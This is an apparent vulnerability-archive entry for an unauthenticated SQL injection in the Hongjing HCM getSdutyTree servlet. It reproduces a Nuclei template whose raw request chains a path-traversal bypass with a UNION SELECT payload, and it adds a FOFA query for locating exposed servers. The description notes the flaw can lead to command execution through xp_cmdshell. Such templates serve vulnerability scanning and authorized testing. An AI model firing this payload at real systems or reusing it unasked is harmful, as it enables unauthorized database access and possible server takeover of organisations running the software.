---
title: 'hjsoft-hcm-sqli: Hongjing HCM - Sql Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Hongjing HCM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hjsoft/hjsoft-hcm-sqli.yaml
biupoc_url: https://poc.biu.life/ti/tlnqzEWWeXQZNHOZrp0bVHNukLFdS2WcIvYL7qQfzm0BW9NQM7TgqwqkMRAFCnson0hf-iJ848L2nBkt2JEhKX-YcoDc
references:
- https://s4e.io/tools/hongjing-hcm-sql-injection
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/hjsoft/hjsoft-ehr-showmedia-sqli.yaml
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://s4e.io/tools/hongjing-hcm-time-based-sql-injection-scanner
- https://mrxn.net/jswz/hjsoft-HrChangeInfoService-sqli.html
- https://blog.csdn.net/qq_40550150/article/details/137384668
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdo60
- https://github.com/hanc00l/some_nuclei_templates/blob/main/HJSOFT-HCM-sql-codesettree.yaml
- https://cloud.tencent.com/developer/article/2396482
- https://cn-sec.com/archives/1803744.html
- https://pentest-tools.com/vulnerabilities-exploits/hongjing-human-resource-management-system-sql-injection-cnvd-2023-08743_1441
- https://github.com/projectdiscovery/nuclei-templates/issues/13351
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%AE%8F%E6%99%AFHCM-pos_dept_post%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cve.imfht.com/intel/456180?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
---

# hjsoft-hcm-sqli: Hongjing HCM - Sql Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tlnqzEWWeXQZNHOZrp0bVHNukLFdS2WcIvYL7qQfzm0BW9NQM7TgqwqkMRAFCnson0hf-iJ848L2nBkt2JEhKX-YcoDc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Hongjing HCM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the /servlet/sduty/getSdutyTree interface of Hongjing HCM. Unauthenticated remote attackers can execute arbitrary commands by exploiting the SQL injection vulnerability with the database xp_cmdshell, thereby controlling the server.

## PoC

```yaml
id: hjsoft-hcm-sqli

info:
  name: Hongjing HCM - Sql Injection
  author: s4e-io
  severity: high
  description: |
    There is a SQL injection vulnerability in the /servlet/sduty/getSdutyTree interface of Hongjing HCM. Unauthenticated remote attackers can execute arbitrary commands by exploiting the SQL injection vulnerability with the database xp_cmdshell, thereby controlling the server.
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%AE%8F%E6%99%AFeHR%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3getSdutyTree%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
    - https://blog.csdn.net/qq_41904294/article/details/140172351
    - https://www.ddpoc.com/DVB-2024-7391.html
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="HJSOFT-HCM"
  tags: sqli,hjsoft,management-system,vuln

http:
  - raw:
      - |
        GET /w_selfservice/oauthservlet/%2e./.%2e/servlet/sduty/getSdutyTree?param=child&target=1&codesetid=1&codeitemid=1%27+UNION+ALL+SELECT+NULL%2CCHAR%28113%29%2BCHAR%28120%29%2BCHAR%28106%29%2BCHAR%28112%29%2BCHAR%28113%29%2BCHAR%28106%29%2BCHAR%28119%29%2BCHAR%2885%29%2BCHAR%2873%29%2BCHAR%2887%29%2BCHAR%2899%29%2BCHAR%2875%29%2BCHAR%28116%29%2BCHAR%2872%29%2BCHAR%28113%29%2BCHAR%28104%29%2BCHAR%28107%29%2BCHAR%2889%29%2BCHAR%28115%29%2BCHAR%28108%29%2BCHAR%2873%29%2BCHAR%2884%29%2BCHAR%2869%29%2BCHAR%2873%29%2BCHAR%2875%29%2BCHAR%2883%29%2BCHAR%2898%29%2BCHAR%28116%29%2BCHAR%28120%29%2BCHAR%2889%29%2BCHAR%2884%29%2BCHAR%2882%29%2BCHAR%28120%29%2BCHAR%2884%29%2BCHAR%28116%29%2BCHAR%2888%29%2BCHAR%28112%29%2BCHAR%2887%29%2BCHAR%2873%29%2BCHAR%28109%29%2BCHAR%28104%29%2BCHAR%2887%29%2BCHAR%28102%29%2BCHAR%2897%29%2BCHAR%2877%29%2BCHAR%28113%29%2BCHAR%28118%29%2BCHAR%28106%29%2BCHAR%28122%29%2BCHAR%28113%29%2CNULL%2CNULL--+Iprd HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body,"qxjpqjwUIWcKtHqhkYslITEIKSbtxYTRxTtXpWImhWfaMqvjzq")'
          - 'contains(header,"text/xml")'
          - "status_code == 200"
        condition: and
# digest: 4a0a00473045022100e61a0562f3cb59ace4a989c95f69ee3f8fc2ceb4aa9886890fd8ce1ba7a1859d022023619a21f57aba6068206c9eb25907a56f36f8ca77791a65af165a3f35507830:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hjsoft-hcm-sqli-hongjing-hcm-sql-injection.yaml`](../../pocs/2025/2025_hjsoft-hcm-sqli-hongjing-hcm-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hjsoft/hjsoft-hcm-sqli.yaml
- https://s4e.io/tools/hongjing-hcm-sql-injection
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/hjsoft/hjsoft-ehr-showmedia-sqli.yaml
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://s4e.io/tools/hongjing-hcm-time-based-sql-injection-scanner
- https://mrxn.net/jswz/hjsoft-HrChangeInfoService-sqli.html
- https://blog.csdn.net/qq_40550150/article/details/137384668
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdo60
- https://github.com/hanc00l/some_nuclei_templates/blob/main/HJSOFT-HCM-sql-codesettree.yaml
- https://cloud.tencent.com/developer/article/2396482
- https://cn-sec.com/archives/1803744.html
- https://pentest-tools.com/vulnerabilities-exploits/hongjing-human-resource-management-system-sql-injection-cnvd-2023-08743_1441
- https://github.com/projectdiscovery/nuclei-templates/issues/13351
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%AE%8F%E6%99%AFHCM-pos_dept_post%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cve.imfht.com/intel/456180?lang=en
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
